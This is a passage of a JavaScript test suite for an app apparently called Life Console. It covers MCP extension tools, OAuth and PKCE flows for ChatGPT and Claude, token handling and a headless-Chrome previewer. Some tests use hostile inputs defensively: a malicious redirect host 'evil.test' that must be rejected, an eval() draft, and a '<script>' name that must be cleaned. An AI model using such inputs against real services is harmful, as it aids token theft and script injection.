  const many = await t('add_result', { name: pkg, under: 'EX1.1', files: [{ path: '~/a.png' }, { path: '/b.pdf', caption: 'B' }] })
  assert.equal((many.text.match(/curl /g) ?? []).length, 2)
  assert.match(many.text, /-T "\$HOME\/a\.png"/)
  assert.equal((await t('add_result', { name: pkg, under: 'EX9', path: '/x.png' })).isError, true, 'the item must exist before the upload')

  // a typed table as CSV; read things back
  const tbl = await t('add_result', { name: pkg, under: 'EX1.1', caption: 'JS by cutoff', label: 'Table 35.1', table: 'cutoff,js\n1,"0.21"\n2,0.18\n' })
  assert.match(tbl.text, /Recorded as RP-01 EX1\.1 Table 1/)
  assert.match((await t('read_extension_file', { name: pkg, file: 'EX1.1 Table 1' })).text, /typed-in table, 3 rows\ncutoff\tjs\n1\t0\.21/)
  const img = await mcpTool(tok, 'read_extension_file', { name: pkg, file: 'EX1.1 Figure 1' })
  assert.match(img.content[0].text, sharp ? /^RP-01 EX1\.1 Figure 1: js_by_cutoff\.png .*, 40×30 px, shown at 40×30/ : /^RP-01 EX1\.1 Figure 1: js_by_cutoff\.png/)
  assert.equal(img.content[1]?.type, 'image', img.content[0].text)
  assert.equal(img.content[1].mimeType, 'image/png')
  const b = (await t('extension_brief', { name: pkg, item: 'EX1.1' })).text
  assert.match(b, /- Figure 1 #\w+ \[Figure 35\.1\]: JS divergence by cutoff \(ref lab\.Evidence\/\w+, file \S+ js_by_cutoff\.png, \d+ bytes, answers RQ1\)\n {4}from \$DATA_DIR\/35_sliding_cutoff\/analysis\/js_by_cutoff\.png @ f373955 by `python analyse\.py`/)
  assert.match(b, /- Table 1 #\w+ \[Table 35\.1\]: JS by cutoff/)

  // creating returns labels; rows as Markdown; a backdated log entry
  const made = await t('change_extension_data', { name: pkg, changes: [
    { op: 'create', type: 'Question', as: 'q', fields: { title: 'Across languages?', status: 'open', order: 2 } },
    { op: 'link', from: '$q', link: 'partOf', to: 'RP-01' },
    { op: 'create', type: 'Question', as: 's', fields: { title: 'Short contexts?', status: 'open', order: 1 } },
    { op: 'link', from: '$s', link: 'partOf', to: 'RQ1' },
    { op: 'create', type: 'Experiment', as: 'x', fields: { title: 'Multilingual sweep', status: 'waiting', waitingOn: 'slurm 812345', jobs: 'slurm 812345' } },
    { op: 'link', from: '$x', link: 'partOf', to: '$s' },
    { op: 'link', from: '$x', link: 'serves', to: '$q' },
    { op: 'create', type: 'Evidence', as: 'e', fields: { title: 'MD', kind: 'table', rows: '| a | b |\n|---|---|\n| 1 | 2 |' } },
    { op: 'link', from: '$e', link: 'partOf', to: 'EX1.1' },
    { op: 'append', ref: 'EX1.1', field: 'log', text: 'Ran the pilot', at: '2026-11-20' },
    { op: 'append', ref: 'EX1.1', field: 'log', text: 'Ran it for real' },
  ] })
  assert.equal(made.isError, undefined, made.text)
  assert.match(made.text, /Labels: \$q lab\.Question\/\w+ = RP-01 RQ2 #\w+, \$s lab\.Question\/\w+ = RP-01 RQ1a #\w+, \$x lab\.Experiment\/\w+ = RP-01 EX1a\.1 #\w+, \$e lab\.Evidence\/\w+ = RP-01 EX1\.1 Table 2 #\w+/)
  d = await doc()
  assert.deepEqual(d.entities.find((r) => r.title === 'MD').rows, [['a', 'b'], ['1', '2']])
  assert.deepEqual(d.entities.find((r) => r.id === 'x1').log.map((e) => [e.text, e.at.slice(0, 10)]).slice(1), [['Ran the pilot', '2026-11-20']])
  assert.equal((await t('change_extension_data', { name: pkg, changes: [{ op: 'append', ref: 'EX1.1', field: 'log', text: 'x', at: '2099-01-01' }] })).isError, true, 'not in the future')
  assert.match((await t('extension_brief', { name: pkg })).text, /- RP-01 EX1a\.1 Multilingual sweep: waiting, no due date\n {4}under .*RQ1a Short contexts\? \(also for RQ2\)\n {4}waiting on: slurm 812345/)

  // labels follow the order; #ids don't. A label that moved since the agent was shown it is refused.
  const shown = (await t('extension_brief', { name: pkg })).text
  const sweepId = /\n {4}EX1\.1 (#\w+) Sliding cutoff/.exec(shown)[1]
  const cur = await jo('GET', '/api/state')
  const moved = structuredClone(cur.body.state)
  moved.entities.push(E('x0', 'Experiment', { title: 'Pilot', status: 'done', order: 0 })) // the person adds one first, on the page
  moved.relations.push({ id: 'r9', s: 'lab.Experiment/x0', p: 'partOf', o: 'lab.Question/q1', by: pkg })
  assert.equal((await jo('PUT', '/api/state', { state: moved, baseVersion: cur.body.version })).status, 200)
  const stale = await t('change_extension_data', { name: pkg, changes: [{ op: 'append', ref: 'EX1.1', field: 'log', text: 'meant for the sweep' }] })
  assert.equal(stale.isError, true)
  assert.match(stale.text, /EX1\.1 has been renumbered since you were shown it: what you knew as EX1\.1, "Sliding cutoff" \(#\w+\), is now RP-01 EX1\.2, and EX1\.1 is now "Pilot"/)
  assert.equal((await doc()).entities.find((r) => r.id === 'x0').log, undefined, 'nothing was changed')
  const byId = await t('change_extension_data', { name: pkg, changes: [{ op: 'append', ref: sweepId, field: 'log', text: 'On 12-02: ran the sweep', at: '2026-12-02' }] })
  assert.equal(byId.isError, undefined, byId.text)
  // a change that moves labels says so, and from then on the new label works
  const ord = await t('change_extension_data', { name: pkg, changes: [{ op: 'update', ref: '#x0', fields: { order: 5 } }] })
  assert.match(ord.text, /Renumbered by this change: .*RP-01 EX1\.1 → RP-01 EX1\.2 \(#x0 Pilot\)/)
  assert.match(ord.text, /RP-01 EX1\.2 → RP-01 EX1\.1 \(#x1 Sliding cutoff\)/)
  assert.match(ord.text, /RP-01 EX1\.2 Figure 1 → RP-01 EX1\.1 Figure 1/, 'results move with their experiment')
  assert.equal((await t('change_extension_data', { name: pkg, changes: [{ op: 'append', ref: 'EX1.1', field: 'log', text: 'the sweep again' }] })).isError, undefined, 'the label it was told works')
  // fix a log entry's date by its id
  const item = (await t('extension_brief', { name: pkg, item: sweepId })).text
  assert.match(item, /\(#\w+, never changes\)/)
  const entry = /- \S+ \S+ Ran it for real \[(\w+)\]/.exec(item)[1]
  const fixed = await t('change_extension_data', { name: pkg, changes: [{ op: 'edit_entry', ref: 'EX1.1', field: 'log', id: entry, at: '2026-11-01' }] })
  assert.equal(fixed.isError, undefined, fixed.text)
  const log = (await doc()).entities.find((r) => r.id === 'x1').log
  assert.deepEqual(log.map((e) => [e.text, e.at.slice(0, 10)]).at(-1), ['Ran it for real', '2026-11-01'], 'resorted: now the oldest')
  assert.equal((await t('change_extension_data', { name: pkg, changes: [{ op: 'edit_entry', ref: 'EX1.1', field: 'log', id: 'nope', at: '2026-11-01' }] })).isError, true)
  // the person's call, not a fault: answered, its experiment has an outcome, no result linked
  await t('change_extension_data', { name: pkg, changes: [{ op: 'update', ref: 'RQ2', fields: { status: 'answered' } }, { op: 'update', ref: 'EX1a.1', fields: { outcome: 'supports' } }] })
  const conf = (await t('extension_brief', { name: pkg })).text
  assert.match(conf, /To confirm with the person[^\n]*\n- RP-01 RQ2 #\w+ Across languages\?: marked answered; ask which of its results answers it, then link it \(answers\) \(EX1a\.1 supports\)/)
  assert.doesNotMatch(conf, /RQ2 Across languages\?: marked answered, but no result backs it/)
  // deleting a result deletes its file; an unused file is listed and can go
  const fig = (await doc()).entities.find((r) => r.type === 'lab.Evidence' && r.name === 'js_by_cutoff.png')
  const del = await t('change_extension_data', { name: pkg, changes: [{ op: 'delete', ref: 'EX1.1 Figure 1' }] })
  assert.match(del.text, new RegExp(`Deleted its file js_by_cutoff\\.png \\(${fig.fileId}\\) too`))
  assert.equal((await jo('GET', `/api/files/${fig.fileId}`)).status, 404)
  const spare = /as file (\S+)\./.exec((await t('add_extension_file', { name: pkg, file_name: 'spare.csv', text: 'a\n1\n' })).text)[1]
  assert.match((await t('extension_files', { name: pkg })).text, new RegExp(`${spare} spare\\.csv .*NOT USED by any record`))
  const fileOfTable = (await t('add_result', { name: pkg, under: 'EX1.1', file: spare, kind: 'data' }))
  assert.match(fileOfTable.text, /Recorded as RP-01 EX1\.1 Data 1/, 'a data file is numbered as data, not as a table')
  assert.match((await t('remove_extension_file', { name: pkg, file: spare })).text, /uses .*delete that record/)

  // a strict brief keeps only the fields it lists; null still clears a stray one; a caveat travels with a result
  const bogus = await t('change_extension_data', { name: pkg, changes: [{ op: 'update', ref: 'EX1.1', fields: { bogusFieldTest: 1, outcome: 'supports' } }] })
  assert.equal(bogus.isError, true)
  assert.match(bogus.text, /bogusFieldTest isn't a field of lab\.Experiment, so nothing was changed\. Its fields: .*caveat/)
  assert.notEqual((await doc()).entities.find((r) => r.id === 'x1').outcome, 'supports', 'all or nothing')
  assert.equal((await t('change_extension_data', { name: pkg, changes: [{ op: 'create', type: 'Question', fields: { title: 'x', stauts: 'open' } }] })).isError, true, 'a misspelt field on create')
  assert.equal((await t('change_extension_data', { name: pkg, changes: [{ op: 'update', ref: 'EX1.1', fields: { bogusFieldTest: null, caveat: 'sample-based' } }] })).isError, undefined)
  const cav = await t('add_result', { name: pkg, under: 'EX1.1', caption: 'Dirty', caveat: 'dirty commit', table: 'a\n1' })
  assert.equal(cav.isError, undefined, cav.text)
  const withCav = (await t('extension_brief', { name: pkg, item: 'EX1.1' })).text
  assert.match(withCav, /caveat: sample-based/)
  assert.match(withCav, /Dirty \(ref [^)]*\)\n {4}caveat: dirty commit/)

  // another extension that declares it reads the lab: shown at install; its claims link to lab records
  const handle = pkg.split('/')[0]
  const PAPER_CODE = CODE.replace("title: 'Habits'", "title: 'Paper'").replaceAll('habits.', 'paper.')
  const pp = await jo('POST', '/api/registry/publish', { name: 'paper', code: PAPER_CODE, visibility: 'private', manifest: { title: 'Paper', says: { reads: [pkg, 'Not A Package'] }, links: [{ id: 'paper.answers', kindOf: 'serves', desc: 'A claim answers a question' }, { id: 'lab.answers', kindOf: 'serves' }, { id: 'paper.odd', kindOf: 'nope' }], brief: { title: 'Paper', levels: [{ type: 'paper.Habit', prefix: 'C', status: 'status' }] } } })
  assert.equal(pp.status, 201, JSON.stringify(pp.body))
  const trust = await jo('GET', `/trust?do=install&pkg=${handle}/paper&hash=${pp.body.hash}`, undefined, NAV)
  assert.match(trust.text, new RegExp(`Reads other extensions</dt><dd class="warn">${pkg.replace('/', '\\/')}: it sees their records and can link to them \\(never changes them\\)`))
  await confirm(jo, `do=install&pkg=${handle}/paper&hash=${pp.body.hash}`)
  const claim = await t('change_extension_data', { name: `${handle}/paper`, changes: [
    { op: 'create', type: 'Habit', as: 'c', fields: { title: 'Dynamics help', status: 'draft' } },
    { op: 'link', from: 'lab:EX1.1 Table 1', link: 'supports', to: '$c' },
    { op: 'link', from: '$c', link: 'about', to: `${pkg}:RQ1` },
  ] })
  assert.equal(claim.isError, undefined, claim.text)
  assert.match((await t('extension_data', { name: `${handle}/paper` })).text, /It reads [^:]+\/lab: link to their records by prefix/)
  assert.match((await t('extension_brief', { name: `${handle}/paper` })).text, /⇄ supports ← lab EX1\.1 Table 1 #\w+ "JS by cutoff"/)
  assert.match((await t('extension_brief', { name: pkg, item: 'EX1.1' })).text, /Links with other extensions:\n- Table 1: supports → paper C-01 #\w+ "Dynamics help" \(draft\) \(linked by Paper\)/)
  const refused = await t('change_extension_data', { name: pkg, changes: [{ op: 'delete', ref: 'EX1.1 Table 1' }] })
  assert.equal(refused.isError, true)
  assert.match(refused.text, /is linked from another extension: paper C-01 .*Nothing was deleted/)
  assert.equal((await t('change_extension_data', { name: pkg, changes: [{ op: 'link', from: 'RQ1', link: 'about', to: 'paper:C-01' }] })).isError, true, "the lab doesn't declare it reads the paper")

  // one call in two extensions: a new lab experiment and the paper's note-carrying link to it, all or nothing
  const both = await t('change_extension_data', { name: `${handle}/paper`, changes: [
    { op: 'create', in: 'lab', type: 'Experiment', as: 'x', fields: { title: 'Rerun', status: 'planned' } },
    { op: 'link', in: pkg, from: '$x', link: 'partOf', to: 'RQ1' },
    { op: 'link', from: '$x', link: 'blocks', to: 'C-01', note: 'the rerun settles it' },
  ] })
  assert.equal(both.isError, undefined, both.text)
  assert.ok(both.text.startsWith(`In ${pkg}:\nCreated lab.Experiment/`), both.text)
  assert.match(both.text, /\nIn [\w-]+\/paper:\nLinked lab\.Experiment\/\w+ blocks paper\.Habit\/\w+ \(note: the rerun settles it\)/)
  assert.match((await t('extension_brief', { name: `${handle}/paper` })).text, /⇄ blocks ← lab EX1\.\d #\w+ "Rerun" \(planned[^)]*\) — note: "the rerun settles it"/)
  const half = await t('change_extension_data', { name: `${handle}/paper`, changes: [
    { op: 'create', in: 'lab', type: 'Experiment', as: 'y', fields: { title: 'Never kept', status: 'planned' } },
    { op: 'link', from: '$y', link: 'nope', to: 'C-01' },
  ] })
  assert.equal(half.isError, true)
  assert.doesNotMatch((await t('extension_brief', { name: pkg, all: true })).text, /Never kept/, 'nothing of a failed call is kept')
  assert.equal((await t('change_extension_data', { name: `${handle}/paper`, changes: [{ op: 'create', in: 'nothere', type: 'X', fields: { title: 'x' } }] })).isError, true)

  // its own link kinds, declared in the manifest: written short ('answers'), kept as 'paper.answers'; others refused
  const own = await t('change_extension_data', { name: `${handle}/paper`, changes: [
    { op: 'create', type: 'Habit', as: 'q', fields: { title: 'Is it dynamics?', status: 'draft' } },
    { op: 'link', from: 'C-01', link: 'answers', to: '$q' },
  ] })
  assert.equal(own.isError, undefined, own.text)
  assert.match(own.text, /Linked paper\.Habit\/\w+ paper\.answers paper\.Habit\//)
  assert.ok((await doc()).relations.some((l) => l.p === 'paper.answers' && l.by === `${handle}/paper`))
  assert.match((await t('change_extension_data', { name: `${handle}/paper`, changes: [{ op: 'link', from: 'C-01', link: 'odd', to: 'C-02' }] })).text, /link must be one of .*paper\.answers, got odd/, 'not a kind of a standard link: dropped')
  assert.equal((await t('change_extension_data', { name: pkg, changes: [{ op: 'link', from: 'RQ1', link: 'answers', to: 'RQ1' }] })).isError, true, "another extension's link isn't the lab's by its short name")

  // a plan in full, with what serves it
  await t('change_extension_data', { name: pkg, changes: [{ op: 'link', from: 'RP-01', link: 'serves', to: 'core.Plan/SP-01' }] })
  const plan = (await t('read_plan', { id: 'SP-01' })).text
  assert.match(plan, /^# SP-01 PhD year 2\nstatus active, health On-track, checked every 7 days\nintent: Publish the cutoff study/)
  assert.match(plan, /- PAPER ACL paper \(doing, by 2027-02-15, P1\)\n {4}done when: Submitted\n {2}- EXPS Experiments done \(doing, 30%, by 2027-01-10\)\n {6}criteria: All RQs answered/)
  assert.match(plan, /Tasks linked to it \(1 open\):\n- T-3 Write intro/)
  assert.match(plan, /Deadlines for its goals:\n- DL-1 ACL/)
  assert.match(plan, new RegExp(`Serving it \\(records linked to this plan\\):\\n- RP-01 \\(${pkg.replace('/', '\\/')}\\) Cutoffs \\(serves\\)`))
  assert.match((await t('read_plan', { id: 'exps' })).text, /^# SP-01/, "a goal's name finds its plan")
  assert.equal((await t('read_plan', { id: 'SP-09' })).isError, true)
})

test('workshop drafts are checked on the server when no workshop is open', async () => {
  const fay = client()
  await fay('POST', '/api/auth/signup', { email: 'static-fay@x.test', password: 'pw-static-1234' }, OWN_IP)
  const tok = await mcpToken(fay)
  const broken = await mcpTool(tok, 'write_draft', { code: "export default { sdk: 1, title: 'Oops', pages: [ }\n", name: 'oops' })
  assert.equal(broken.isError, true)
  assert.match(broken.content[0].text, /isn't open[\s\S]*HAS ERRORS[\s\S]*syntax/)
  const evil = await mcpTool(tok, 'write_draft', { code: "export default { sdk: 1, title: 'E', start() { eval('1') } }\n" })
  assert.match(evil.content[0].text, /eval[\s\S]*publishing refuses/)
  const fine = await mcpTool(tok, 'write_draft', { code: "export const n = 1\nexport default { sdk: 1, title: 'Fine' }\n" })
  assert.equal(fine.isError, undefined, fine.content[0].text)
  assert.match(fine.content[0].text, /no errors/)
})

test('Settings → Claude: shows whether Claude is connected and may see the planner', async () => {
  const gus = client()
  await gus('POST', '/api/auth/signup', { email: 'set-gus@x.test', password: 'pw-set-12345' }, OWN_IP)
  const st = async () => { const b = (await gus('GET', '/api/claude')).body; return { connected: b.connected, planner: b.planner, machines: b.machines.map((m) => `${m.machine || '-'} ${m.planner}`) } }
  assert.deepEqual(await st(), { connected: false, planner: false, machines: [] })
  const tok = await mcpToken(gus)
  assert.deepEqual(await st(), { connected: true, planner: false, machines: ['- false'] })
  await confirm(gus, 'do=claude-planner&back=/app%23/settings')
  assert.deepEqual(await st(), { connected: true, planner: true, machines: ['- true'] })
  assert.equal((await raw('GET', '/api/claude', undefined, { Authorization: `Bearer ${tok}` })).status, 401, "Claude's own token can't read it")
  assert.equal((await gus('POST', '/api/claude', {})).status, 404, 'no way to switch it outside the trusted page')
})

test('OAuth consent lets the browser follow the code back to a local app on its loopback port', async () => {
  const c = client()
  await c('POST', '/api/auth/signup', { email: 'codex-loopback@x.test', password: 'pw-codex-1234' }, { 'X-Forwarded-For': '10.9.9.22' })
  const redirect = 'http://127.0.0.1:53681/callback/lisQzXLtWYy_'
  const reg = await raw('POST', '/oauth/register', JSON.stringify({ client_name: 'Codex', redirect_uris: [redirect] }), { 'Content-Type': 'application/json' })
  assert.equal(reg.status, 201)
  const clientId = JSON.parse(reg.text).client_id
  const challenge = crypto.createHash('sha256').update('verifier-123').digest('base64url')
  const authorize = `/oauth/authorize?client_id=${encodeURIComponent(clientId)}&redirect_uri=${encodeURIComponent(redirect)}&response_type=code&state=st-2&code_challenge=${challenge}&code_challenge_method=S256`
  const page = await c('GET', authorize, undefined, NAV)
  assert.equal(page.status, 200, page.text.slice(0, 200))
  // Chrome and Safari check form-action again on the redirect: without the loopback origin the tab silently stays here
  assert.match(page.headers.get('content-security-policy'), /form-action 'self' http:\/\/127\.0\.0\.1:53681/)
  const done = await c('POST', '/trust', new URLSearchParams({ nonce: nonceOf(page.text), do: 'chatgpt', decision: 'yes' }).toString(), NAV)
  assert.equal(done.status, 303)
  assert.match(done.headers.get('content-security-policy'), /form-action 'self' http:\/\/127\.0\.0\.1:53681/)
  assert.match(done.headers.get('location'), /^http:\/\/127\.0\.0\.1:53681\/callback\/lisQzXLtWYy_\?code=lcoa_/)
})

test('ChatGPT connects over OAuth: registration, consent, PKCE, planner access, refresh and disconnect', async () => {
  const ivy = client()
  await ivy('POST', '/api/auth/signup', { email: 'chatgpt-ivy@x.test', password: 'pw-chatgpt-1234' }, { 'X-Forwarded-For': '10.9.9.21' })
  await ivy('PUT', '/api/state', { state: { schemaVersion: 2, settings: { timezone: 'UTC' }, todos: [{ id: 'T-1', title: 'ChatGPT finds this', done: false }], deadlines: [], plans: [] }, baseVersion: 0 })
  // the MCP tells ChatGPT where to sign in
  assert.deepEqual(JSON.parse((await raw('GET', '/.well-known/oauth-protected-resource')).text), {
    resource: 'http://lc.test/mcp', authorization_servers: ['http://lc.test'], scopes_supported: ['extensions', 'planner'],
    bearer_methods_supported: ['header'], resource_name: 'Life Console', resource_documentation: 'http://lc.test/plugins/sdk',
  })
  const authMeta = JSON.parse((await raw('GET', '/.well-known/oauth-authorization-server')).text)
  assert.deepEqual(authMeta.code_challenge_methods_supported, ['S256'])
  assert.equal(authMeta.authorization_endpoint, 'http://lc.test/oauth/authorize')
  assert.equal(authMeta.registration_endpoint, 'http://lc.test/oauth/register')

  // ChatGPT registers itself (DCR); only OpenAI's redirect hosts are accepted
  const bad = await raw('POST', '/oauth/register', JSON.stringify({ redirect_uris: ['https://evil.test/cb'] }), { 'Content-Type': 'application/json' })
  assert.equal(bad.status, 400)
  const reg = await raw('POST', '/oauth/register', JSON.stringify({ client_name: 'ChatGPT', redirect_uris: ['https://chatgpt.com/connector_platform_oauth_redirect'], token_endpoint_auth_method: 'none' }), { 'Content-Type': 'application/json' })
  assert.equal(reg.status, 201)
  const clientId = JSON.parse(reg.text).client_id

  const verifier = crypto.randomBytes(48).toString('base64url')
  const challenge = crypto.createHash('sha256').update(verifier).digest('base64url')
  const redirect = 'https://chatgpt.com/connector_platform_oauth_redirect'
  const authorize = `/oauth/authorize?client_id=${encodeURIComponent(clientId)}&redirect_uri=${encodeURIComponent(redirect)}&response_type=code&state=st-1&code_challenge=${challenge}&code_challenge_method=S256`
  const page = await ivy('GET', authorize, undefined, NAV)
  assert.match(page.text, /Connect ChatGPT to Life Console/)
  assert.match(page.text, /name="planner" value="1" checked/)
  // the browser follows the form's redirect to ChatGPT only if form-action names it
  assert.match(page.headers.get('content-security-policy'), /form-action 'self' https:\/\/chatgpt\.com/)
  const nonce = nonceOf(page.text)
  const done = await ivy('POST', '/trust', new URLSearchParams({ nonce, do: 'chatgpt', decision: 'yes', planner: '1' }).toString(), NAV)
  assert.equal(done.status, 303)
  assert.match(done.headers.get('content-security-policy'), /form-action 'self' https:\/\/chatgpt\.com/)
  const back = new URL(done.headers.get('location'))
  assert.equal(back.origin + back.pathname, redirect)
  assert.equal(back.searchParams.get('state'), 'st-1')
  const code = back.searchParams.get('code')

  const exchange = await raw('POST', '/oauth/token', new URLSearchParams({ grant_type: 'authorization_code', code, redirect_uri: redirect, client_id: clientId, code_verifier: verifier }).toString(), { 'Content-Type': 'application/x-www-form-urlencoded' })
  assert.equal(exchange.status, 200, exchange.text)
  const first = JSON.parse(exchange.text)
  assert.match(first.access_token, /^lct_/)
  assert.equal(first.scope, 'extensions planner')
  assert.ok(first.refresh_token)
  assert.match((await mcpTool(first.access_token, 'find_in_planner', { query: 'ChatGPT finds' })).content[0].text, /ChatGPT finds this/, 'one consent: planner included')

  const st = (await ivy('GET', '/api/claude')).body.chatgpt
  assert.equal(st.connected, true)
  assert.equal(st.planner, true)
  assert.equal(JSON.stringify(st).includes(first.access_token), false, 'the token never leaves the browser')

  // the code works once; refresh rotates
  assert.equal((await raw('POST', '/oauth/token', new URLSearchParams({ grant_type: 'authorization_code', code, redirect_uri: redirect, client_id: clientId, code_verifier: verifier }).toString(), { 'Content-Type': 'application/x-www-form-urlencoded' })).status, 400)
  const refreshed = await raw('POST', '/oauth/token', new URLSearchParams({ grant_type: 'refresh_token', refresh_token: first.refresh_token, client_id: clientId }).toString(), { 'Content-Type': 'application/x-www-form-urlencoded' })
  assert.equal(refreshed.status, 200)
  const second = JSON.parse(refreshed.text)
  assert.notEqual(second.access_token, first.access_token)
  assert.equal((await raw('POST', '/oauth/token', new URLSearchParams({ grant_type: 'refresh_token', refresh_token: first.refresh_token, client_id: clientId }).toString(), { 'Content-Type': 'application/x-www-form-urlencoded' })).status, 400, 'a refresh token works once')

  // planner access can be switched off, and ChatGPT is asked to confirm it in the trusted page
  await confirm(ivy, 'do=chatgpt-planner-off')
  const no = (await mcpTool(second.access_token, 'today')).content[0].text
  assert.match(no, /ChatGPT can't see this person's planner/)
  assert.match(no, /\/trust\?do=chatgpt-planner/)
  assert.match((await mcpTool(second.access_token, 'find_in_planner', { query: 'ChatGPT' })).content[0].text, /ChatGPT can't see/)

  // a refresh follows the person's choice: turning planner off is not undone by a new access token
  const afterOff = await raw('POST', '/oauth/token', new URLSearchParams({ grant_type: 'refresh_token', refresh_token: second.refresh_token, client_id: clientId }).toString(), { 'Content-Type': 'application/x-www-form-urlencoded' })
  assert.equal(afterOff.status, 200, afterOff.text)
  const third = JSON.parse(afterOff.text)
  assert.equal(third.scope, 'extensions')
  assert.match((await mcpTool(third.access_token, 'today')).content[0].text, /ChatGPT can't see/)

  await confirm(ivy, 'do=chatgpt-remove')
  assert.equal((await raw('POST', '/mcp', JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/list' }), { 'Content-Type': 'application/json', Authorization: `Bearer ${third.access_token}` })).status, 401)
  assert.equal((await ivy('GET', '/api/claude')).body.chatgpt.connected, false)
})

test('Claude on several machines: each its own connection, full access in one step, the others stay connected', async () => {
  const hel = client()
  await hel('POST', '/api/auth/signup', { email: 'machines-hel@x.test', password: 'pw-machines-1234' }, OWN_IP)
  await hel('PUT', '/api/state', { state: { schemaVersion: 2, settings: { timezone: 'UTC' }, todos: [{ id: 'T-1', title: 'Write intro', done: false }], deadlines: [], plans: [] }, baseVersion: 0 })
  const page = await hel('GET', '/trust?do=claude&machine=MacBook%20Pro', undefined, NAV)
  assert.match(page.text, /<b>MacBook Pro<\/b>/)
  assert.match(page.text, /<form[^]*name="planner" value="1" checked[^]*<\/form>/, 'planner access is offered, ticked, inside the form')
  const connect = async (machine, fields) => {
    const done = await confirm(hel, `do=claude&machine=${encodeURIComponent(machine)}`, fields)
    assert.match(done.text, /claude mcp add --scope user --transport http life-console http:\/\/[^ ]+\/mcp --header &quot;Authorization: Bearer lct_/)
    return /Bearer (lct_[^&"\s]+)/.exec(done.text)[1]
  }
  const mac = await connect('MacBook Pro', { planner: '1' })
  const lab = await connect('Lab workstation', {})
  assert.match((await mcpTool(mac, 'find_in_planner', { query: 'intro' })).content[0].text, /Write intro/, 'one step: the planner too')
  const no = (await mcpTool(lab, 'today')).content[0].text
  assert.match(no, /trust\?do=claude-planner&machine=Lab%20workstation/, 'the link names the machine')
  const machines = (await hel('GET', '/api/claude')).body.machines
  assert.deepEqual(machines.map((m) => [m.machine, m.planner]), [['MacBook Pro', true], ['Lab workstation', false]])
  assert.ok(machines[0].lastUsedAt, 'it says when it was last used')
  assert.equal(JSON.stringify(machines).includes('lct_'), false, 'tokens never leave the trusted page')

  await confirm(hel, 'do=claude-planner&machine=Lab%20workstation')
  assert.match((await mcpTool(lab, 'find_in_planner', { query: 'intro' })).content[0].text, /Write intro/)
  // reconnecting one machine replaces only its token
  const mac2 = await connect('MacBook Pro', { planner: '1' })
  assert.equal((await raw('POST', '/mcp', JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/list' }), { 'Content-Type': 'application/json', Authorization: `Bearer ${mac}` })).status, 401, 'the old MacBook token stops')
  assert.match((await mcpTool(mac2, 'find_in_planner', { query: 'intro' })).content[0].text, /Write intro/)
  assert.match((await mcpTool(lab, 'find_in_planner', { query: 'intro' })).content[0].text, /Write intro/, 'the lab machine stays connected')
  // disconnect one
  await confirm(hel, 'do=claude-remove&machine=Lab%20workstation')
  assert.equal((await raw('POST', '/mcp', JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/list' }), { 'Content-Type': 'application/json', Authorization: `Bearer ${lab}` })).status, 401)
  assert.deepEqual((await hel('GET', '/api/claude')).body.machines.map((m) => m.machine), ['MacBook Pro'])
  assert.match((await hel('GET', '/trust?do=claude&machine=%3Cscript%3EEvil', undefined, NAV)).text, /<b>scriptEvil<\/b>/, 'names are cleaned')
})

// The server's previewer (server/previewer.mjs) against a real headless Chrome. Runs when PREVIEW_CHROME names a
// Chrome binary and the app is built (dist/preview.html); skipped otherwise.
const CHROME = process.env.PREVIEW_CHROME
test('server previewer: Claude previews, screenshots and clicks through a draft with no browser of theirs', { skip: !CHROME && 'set PREVIEW_CHROME to a Chrome binary' }, async () => {
  const { spawn } = await import('node:child_process')
  const fs = await import('node:fs')
  const os = await import('node:os')
  const path = await import('node:path')
  const dist = path.resolve(import.meta.dirname, '../dist')
  assert.ok(fs.existsSync(path.join(dist, 'preview.html')), 'npm run build first')
  const profile = fs.mkdtempSync(path.join(os.tmpdir(), 'lc-chrome-'))
  const port = 9300 + (process.pid % 500)
  const chrome = spawn(CHROME, ['--headless=new', `--remote-debugging-port=${port}`, `--user-data-dir=${profile}`, '--no-first-run',
    // like the previewer container (no internet): outside hosts never answer, so a request there would hang
    '--host-resolver-rules=MAP fonts.googleapis.com 10.255.255.1, MAP fonts.gstatic.com 10.255.255.1', 'about:blank'], { stdio: 'ignore' })
  let app2, s2
  try {
    for (let i = 0; i < 50; i++) { try { if ((await fetch(`http://127.0.0.1:${port}/json/version`)).ok) break } catch { /* starting */ } await new Promise((r) => setTimeout(r, 200)) }
    s2 = http.createServer((q, r) => app2.handler(q, r))
    await new Promise((r) => s2.listen(0, '127.0.0.1', r))
    const appPort = s2.address().port
    const cfg = loadConfig({ DATABASE_URL: dbUrl, PUSH_DRY_RUN: '1', APP_URL: `http://127.0.0.1:${appPort}`, DIST: dist, PREVIEWER_URL: `http://127.0.0.1:${port}`, TRUST_PROXY: '1' })
    app2 = await createApp({ cfg, db: conn.db, pool: conn.pool, log: quiet })
    const saveBase = base
    base = `http://127.0.0.1:${appPort}`
    try {
      const hal = client()
      await hal('POST', '/api/auth/signup', { email: 'prev-hal@x.test', password: 'pw-prev-1234' }, { 'X-Forwarded-For': '10.8.8.8' })
      const tok = await mcpToken(hal)
      const COUNTER = `export default { sdk: 1, title: 'Counter', pages: [{ title: 'Counter', mount(el) {
        let n = 0
        const draw = () => { el.innerHTML = '<div class="lc-card"><span class="lc-big">' + n + '</span> <button class="lc-btn" id="up">Add one</button><input id="name"></div>'; el.querySelector('#up').onclick = () => { n++; draw() } }
        draw()
      } }] }\n`
      const w = await mcpTool(tok, 'write_draft', { code: COUNTER, name: 'counter' })
      assert.equal(w.isError, undefined, w.content[0].text)
      assert.match(w.content[0].text, /Preview: works[\s\S]*\[Page 1: Counter\] 0 Add one/)
      assert.match((await mcpTool(tok, 'read_draft')).content[0].text, /Preview: works/, 'the result is kept for publish and use_draft')

      const p = await mcpTool(tok, 'preview_draft', { viewport: 'both', screenshots: true, steps: [{ click: '#up' }, { click: 'text=Add one' }, { type: 'Ann', into: '#name' }] })
      assert.equal(p.isError, undefined, p.content[0].text)
      assert.match(p.content[0].text, /\[Page 1: Counter\] 2 Add one/)
      assert.match(p.content[0].text, /clicked #up[\s\S]*clicked text=Add one[\s\S]*typed "Ann" into #name/)
      const imgs = p.content.filter((x) => x.type === 'image')
      assert.equal(imgs.length, 2, 'phone and desktop')
      assert.equal(Buffer.from(imgs[0].data, 'base64').subarray(1, 4).toString(), 'PNG')
      // one screen high, at 1 CSS pixel per pixel: a phone shot is 390 wide, not 780 (4× fewer pixels to read)
      const size = (b64) => { const b = Buffer.from(b64, 'base64'); return [b.readUInt32BE(16), b.readUInt32BE(20)] }
      const [pw, ph] = size(imgs[0].data)
